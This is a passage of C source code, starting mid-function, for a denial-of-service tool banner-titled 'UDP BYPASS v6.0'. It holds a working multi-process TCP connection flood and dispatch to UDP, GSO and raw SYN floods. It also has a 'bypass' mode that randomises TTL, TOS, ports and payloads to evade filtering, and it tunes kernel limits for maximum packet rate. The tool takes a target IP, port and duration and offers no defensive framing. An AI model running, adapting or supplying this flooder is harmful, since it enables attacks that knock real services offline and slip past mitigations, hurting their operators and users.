        if (sendto(sock, packet, ntohs(iph->tot_len), MSG_DONTWAIT,
                   (struct sockaddr *)&dest, sizeof(dest)) > 0) {
            local_pkt++;
        }
    }

    if (shared_pkt_count) __sync_fetch_and_add(shared_pkt_count, local_pkt);
    close(sock);
}

/* ==================== TCP CONNECTION FLOOD (OPTIMIZED) ==================== */
static void flood_tcp_conn(config_t *cfg, int thread_id) {
    struct sockaddr_in target;
    target.sin_family = AF_INET;
    inet_pton(AF_INET, cfg->ip_target, &target.sin_addr);

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;
    uint64_t local_pkt = 0;
    int loop_count = 0;

    /* Pre-set options to avoid per-socket setsockopt overhead */
    const struct linger rst_linger = { .l_onoff = 1, .l_linger = 0 };
    const int one = 1;
    const int sndbuf = 262144; /* 256KB send buffer */

    /* Try to enable TCP Fast Open on this system */
    int tfo_available = 1;
    {
        int test_sock = socket(AF_INET, SOCK_STREAM, 0);
        if (test_sock >= 0) {
            int qlen = 5;
            if (setsockopt(test_sock, IPPROTO_TCP, TCP_FASTOPEN, &qlen, sizeof(qlen)) < 0)
                tfo_available = 0;
            close(test_sock);
        }
    }

    /* Pre-generate iovec arrays for writev batching */
    struct iovec iovs[TCP_SEND_ROUNDS];

    while (1) {
        if (++loop_count >= 8) { /* Check time every 8 batches (~4096 connections) */
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            uint64_t now_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
            if (now_ns >= end_ns) break;
            if (shared_pkt_count) __sync_fetch_and_add(shared_pkt_count, local_pkt);
            local_pkt = 0;
        }

        int socks[TCP_CONN_BATCH];

        /* ===== PHASE 1: Blast-open connections ===== */
        for (int i = 0; i < TCP_CONN_BATCH; i++) {
            /* SOCK_NONBLOCK avoids extra fcntl syscall */
            socks[i] = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK, 0);
            if (socks[i] < 0) { socks[i] = -1; continue; }

            /* Batch setsockopt: RST-close + NODELAY + REUSEADDR + SNDBUF */
            setsockopt(socks[i], SOL_SOCKET, SO_LINGER, &rst_linger, sizeof(rst_linger));
            setsockopt(socks[i], IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
            setsockopt(socks[i], SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
            setsockopt(socks[i], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

            if (cfg->bypass_mode) {
                int ttl = TTL_MIN + (fast_rand() % (TTL_MAX - TTL_MIN + 1));
                setsockopt(socks[i], IPPROTO_IP, IP_TTL, &ttl, sizeof(ttl));
                int tos = TOS_VALUES[fast_rand() % TOS_VALUES_COUNT];
                setsockopt(socks[i], IPPROTO_IP, IP_TOS, &tos, sizeof(tos));
            }

            target.sin_port = (cfg->port == 0)
                ? htons(1 + (fast_rand() % 65534))
                : htons(cfg->port);

            /* TCP Fast Open: send data WITH the SYN packet */
            if (tfo_available) {
                int mlen;
                char *payload;
                if (cfg->bypass_mode) {
                    payload = get_mutated_payload(&mlen);
                } else {
                    int idx = next_payload_idx();
                    mlen = payload_lens[idx];
                    payload = payloads[idx];
                }
                if (mlen > cfg->packet_size) mlen = cfg->packet_size;
                int ret = sendto(socks[i], payload, mlen,
                                 MSG_FASTOPEN | MSG_DONTWAIT | MSG_NOSIGNAL,
                                 (struct sockaddr *)&target, sizeof(target));
                if (ret > 0) local_pkt++;
                else if (ret < 0 && errno != EINPROGRESS && errno != EAGAIN)
                    tfo_available = 0; /* TFO not working, disable */
            } else {
                connect(socks[i], (struct sockaddr *)&target, sizeof(target));
            }
            local_pkt++; /* SYN sent */
        }

        /* ===== PHASE 2: Multi-round data blast (NO sleep) ===== */
        for (int round = 0; round < TCP_SEND_ROUNDS; round++) {
            for (int i = 0; i < TCP_CONN_BATCH; i++) {
                if (socks[i] < 0) continue;
                int mlen;
                char *payload;
                if (cfg->bypass_mode) {
                    payload = get_mutated_payload(&mlen);
                } else {
                    int idx = next_payload_idx();
                    mlen = payload_lens[idx];
                    payload = payloads[idx];
                }
                if (mlen > cfg->packet_size) mlen = cfg->packet_size;
                int ret = send(socks[i], payload, mlen, MSG_DONTWAIT | MSG_NOSIGNAL);
                if (ret > 0) {
                    local_pkt++;
                } else if (ret < 0 && errno != EAGAIN && errno != EWOULDBLOCK
                           && errno != EINPROGRESS && errno != ENOTCONN) {
                    /* Dead socket, mark for skip */
                    close(socks[i]);
                    socks[i] = -1;
                }
            }
        }

        /* ===== PHASE 3: Writev burst — blast multiple buffers at once ===== */
        for (int i = 0; i < TCP_CONN_BATCH; i++) {
            if (socks[i] < 0) continue;
            int total_iov = 0;
            for (int v = 0; v < TCP_SEND_ROUNDS && v < 8; v++) {
                int mlen;
                char *payload;
                if (cfg->bypass_mode) {
                    payload = get_mutated_payload(&mlen);
                } else {
                    int idx = next_payload_idx();
                    mlen = payload_lens[idx];
                    payload = payloads[idx];
                }
                if (mlen > cfg->packet_size) mlen = cfg->packet_size;
                iovs[v].iov_base = payload;
                iovs[v].iov_len = mlen;
                total_iov++;
            }
            ssize_t w = writev(socks[i], iovs, total_iov);
            if (w > 0) local_pkt += total_iov;
        }

        /* ===== PHASE 4: RST-close all (SO_LINGER already set) ===== */
        for (int i = 0; i < TCP_CONN_BATCH; i++) {
            if (socks[i] >= 0) close(socks[i]);
        }
    }

    if (shared_pkt_count) __sync_fetch_and_add(shared_pkt_count, local_pkt);
}

/* ==================== THREAD ENTRY ==================== */
void* flood_thread(void *arg) {
    thread_arg_t *thread = (thread_arg_t *)arg;
    config_t *cfg = thread->cfg;

    bind_core(thread->thread_id);
    seed_rng(thread->thread_id + thread->process_id * 10000);
    build_shuffle_table();

    switch (cfg->method) {
    case METHOD_TCP_SYN:
        flood_tcp_syn(cfg, thread->thread_id);
        break;
    case METHOD_TCP_CONN:
        flood_tcp_conn(cfg, thread->thread_id);
        break;
    default: /* METHOD_UDP */
        if (cfg->use_gso)
            flood_gso(cfg, thread->thread_id);
        else
            flood_sendmmsg(cfg, thread->thread_id);
        break;
    }

    return NULL;
}

/* ==================== RUN FLOOD ==================== */
void run_flood(config_t *cfg, int process_id) {
    pthread_t tid[MAX_THREADS];
    thread_arg_t args[MAX_THREADS];

    for (int i = 0; i < cfg->threads; i++) {
        args[i].cfg = cfg;
        args[i].thread_id = i;
        args[i].process_id = process_id;
        pthread_create(&tid[i], NULL, flood_thread, &args[i]);
    }
    for (int i = 0; i < cfg->threads; i++)
        pthread_join(tid[i], NULL);
}

/* ==================== GSO CHECK ==================== */
static int check_gso_support(void) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return 0;
    uint16_t val = 1472;
    int ret = setsockopt(sock, SOL_UDP, UDP_SEGMENT, &val, sizeof(val));
    close(sock);
    return (ret == 0);
}

/* ==================== STATS THREAD ==================== */
static void* stats_thread(void *arg) {
    config_t *cfg = (config_t *)arg;
    if (!shared_pkt_count || !shared_running) return NULL;
    uint64_t prev = 0;
    while (*shared_running) {
        sleep(STATS_INTERVAL_SEC);
        uint64_t cur = *shared_pkt_count;
        uint64_t diff = cur - prev;
        double pps = (double)diff / STATS_INTERVAL_SEC;
        double mbps = (pps * cfg->packet_size * 8.0) / 1000000.0;
        printf("\r[STATS] ~%.0f pps | ~%.1f Mbps | Total: %lu pkts   ",
               pps, mbps, (unsigned long)cur);
        fflush(stdout);
        prev = cur;
    }
    printf("\n");
    return NULL;
}

/* ==================== KERNEL TUNING ==================== */
static void auto_tune_kernel(void) {
    /* Try to increase kernel buffer limits — requires root */
    FILE *f;
    f = fopen("/proc/sys/net/core/wmem_max", "w");
    if (f) { fprintf(f, "%d", SNDBUF_SIZE); fclose(f); }
    f = fopen("/proc/sys/net/core/wmem_default", "w");
    if (f) { fprintf(f, "%d", SNDBUF_SIZE / 2); fclose(f); }
    f = fopen("/proc/sys/net/core/netdev_budget", "w");
    if (f) { fprintf(f, "600"); fclose(f); }
    f = fopen("/proc/sys/net/core/netdev_budget_usecs", "w");
    if (f) { fprintf(f, "8000"); fclose(f); }
    /* Disable conntrack if possible */
    f = fopen("/proc/sys/net/netfilter/nf_conntrack_udp_timeout", "w");
    if (f) { fprintf(f, "1"); fclose(f); }
    f = fopen("/proc/sys/net/netfilter/nf_conntrack_udp_timeout_stream", "w");
    if (f) { fprintf(f, "1"); fclose(f); }
}

/* ==================== MAIN ==================== */
int main(int argc, char *argv[]) {
    if (argc < 4) {
        printf("╔══════════════════════════════════════════════════╗\n");
        printf("║     UDP BYPASS v6.0 — MAXIMUM POWER ENGINE      ║\n");
        printf("╠══════════════════════════════════════════════════╣\n");
        printf("║ Usage: %s <ip> <port> <dur> [opts...]           ║\n", argv[0]);
        printf("╠══════════════════════════════════════════════════╣\n");
        printf("║ Args: ip port dur [pkt=%d] [burst=%d]      ║\n", MAX_PACKET_SIZE, MAX_BURST);
        printf("║       [threads=auto] [procs=auto] [bypass=1]    ║\n");
        printf("║       [method=0] (0=UDP 1=SYN 2=TCP)            ║\n");
        printf("╠══════════════════════════════════════════════════╣\n");
        printf("║ PERFORMANCE:                                     ║\n");
        printf("║  • GSO: 1 syscall = ~44 packets (auto-detect)   ║\n");
        printf("║  • sendmmsg batch up to 8192 packets             ║\n");
        printf("║  • 16 sockets/thread, 128MB send buffers         ║\n");
        printf("║  • Adaptive burst sizing                         ║\n");
        printf("║  • Auto kernel tuning                            ║\n");
        printf("║  • Live PPS/Mbps stats                           ║\n");
        printf("╠══════════════════════════════════════════════════╣\n");
        printf("║ BYPASS (bypass=1):                               ║\n");
        printf("║  • TTL randomization (32-255)                    ║\n");
        printf("║  • TOS/DSCP rotation (8 classes)                 ║\n");
        printf("║  • Source port randomization                     ║\n");
        printf("║  • Payload XOR mutation + size jitter            ║\n");
        printf("║  • Socket recycling every %ds                    ║\n", SOCKET_RECYCLE_SEC);
        printf("║  • Dest port spread (port=0 for random)          ║\n");
        printf("║  • TTL/TOS hopping per socket cycle              ║\n");
        printf("║  • 38+ protocol payloads                         ║\n");
        printf("╠══════════════════════════════════════════════════╣\n");
        printf("║ METHODS:                                         ║\n");
        printf("║  • method=0: UDP flood (default)                 ║\n");
        printf("║  • method=1: TCP SYN flood (raw, needs root)     ║\n");
        printf("║  • method=2: TCP connection flood (no root)      ║\n");
        printf("╚══════════════════════════════════════════════════╝\n");
        return 1;
    }

    config_t cfg;
    memset(&cfg, 0, sizeof(cfg));
    strncpy(cfg.ip_target, argv[1], sizeof(cfg.ip_target) - 1);
    cfg.port = atoi(argv[2]);
    cfg.duration = atoi(argv[3]);
    cfg.packet_size = (argc >= 5) ? atoi(argv[4]) : MAX_PACKET_SIZE;
    cfg.burst_size = (argc >= 6) ? atoi(argv[5]) : MAX_BURST;

    int nproc = sysconf(_SC_NPROCESSORS_ONLN);
    cfg.threads = (argc >= 7) ? atoi(argv[6]) : nproc;
    if (cfg.threads > MAX_THREADS) cfg.threads = MAX_THREADS;
    if (cfg.threads < 1) cfg.threads = 1;

    cfg.num_processes = (argc >= 8) ? atoi(argv[7]) : nproc;
    if (cfg.num_processes > 256) cfg.num_processes = 256;
    if (cfg.num_processes < 1) cfg.num_processes = 1;

    cfg.bypass_mode = (argc >= 9) ? atoi(argv[8]) : 1; /* ON by default */
    cfg.method = (argc >= 10) ? atoi(argv[9]) : METHOD_UDP;
    if (cfg.method < 0 || cfg.method > 2) cfg.method = METHOD_UDP;
    cfg.use_gso = (cfg.method == METHOD_UDP) ? check_gso_support() : 0;

    /* Auto-tune kernel */
    auto_tune_kernel();
    signal(SIGPIPE, SIG_IGN); /* Prevent SIGPIPE on broken TCP connections */

    /* Shared stats */
    init_shared_stats();

    int total_sockets = cfg.num_processes * cfg.threads * SOCKETS_PER_THREAD;
    int pkts_per_syscall = cfg.use_gso ? (GSO_BATCH_SIZE / cfg.packet_size) : cfg.burst_size;

    printf("╔══════════════════════════════════════════════════╗\n");
    printf("║     UDP BYPASS v6.0 — MAXIMUM POWER ENGINE      ║\n");
    printf("╠══════════════════════════════════════════════════╣\n");
    printf("║ Target    : %-36s║\n", cfg.ip_target);
    printf("║ Port      : %-36d║\n", cfg.port);
    printf("║ Duration  : %-34ds ║\n", cfg.duration);
    printf("║ Pkt Size  : %-34dB ║\n", cfg.packet_size);
    printf("║ Processes : %-36d║\n", cfg.num_processes);
    printf("║ Threads   : %-36d║\n", cfg.threads);
    printf("║ Sockets   : %-36d║\n", total_sockets);
    printf("║ GSO Mode  : %-36s║\n", cfg.use_gso ? "ON (~44 pkts/syscall)" : "OFF (sendmmsg)");
    printf("║ Pkts/call : ~%-35d║\n", pkts_per_syscall);
    printf("║ Burst     : %-36d║\n", cfg.burst_size);
    printf("║ Sndbuf    : %-34dMB ║\n", SNDBUF_SIZE / 1024 / 1024);
    printf("║ Bypass    : %-36s║\n", cfg.bypass_mode ? "ON (full evasion)" : "OFF");
    const char *method_str = cfg.method == METHOD_TCP_SYN  ? "TCP SYN (raw socket)"
                           : cfg.method == METHOD_TCP_CONN ? "TCP CONN (connect flood)"
                           : "UDP flood";
    printf("║ Method    : %-36s║\n", method_str);
    printf("╠══════════════════════════════════════════════════╣\n");
    if (cfg.bypass_mode) {
        printf("║ BYPASS: TTL-hop TOS-rotate SrcPort-rand         ║\n");
        printf("║         Payload-mutate Socket-recycle(%ds)       ║\n", SOCKET_RECYCLE_SEC);
        printf("║         Adaptive-burst Port-spread               ║\n");
        printf("╠══════════════════════════════════════════════════╣\n");
    }

    printf("[*] Generating payloads...\n");
    generate_payloads();
    printf("[*] Loaded %d payloads (38+ protocols + random junk)\n", total_payloads);
    printf("[+] LAUNCHING FLOOD — %d workers × %d sockets = %d channels\n",
           cfg.num_processes * cfg.threads, SOCKETS_PER_THREAD, total_sockets);

    /* Stats thread */
    pthread_t stats_tid;
    pthread_create(&stats_tid, NULL, stats_thread, &cfg);

    for (int i = 0; i < cfg.num_processes; i++) {
        pid_t pid = fork();
        if (pid == 0) {
            run_flood(&cfg, i);
            exit(0);
        }
    }

    for (int i = 0; i < cfg.num_processes; i++) wait(NULL);

    if (shared_running) *shared_running = 0;
    pthread_join(stats_tid, NULL);

    printf("[+] Flood complete. Total packets: %lu\n",
           shared_pkt_count ? (unsigned long)*shared_pkt_count : 0);
    return 0;
}
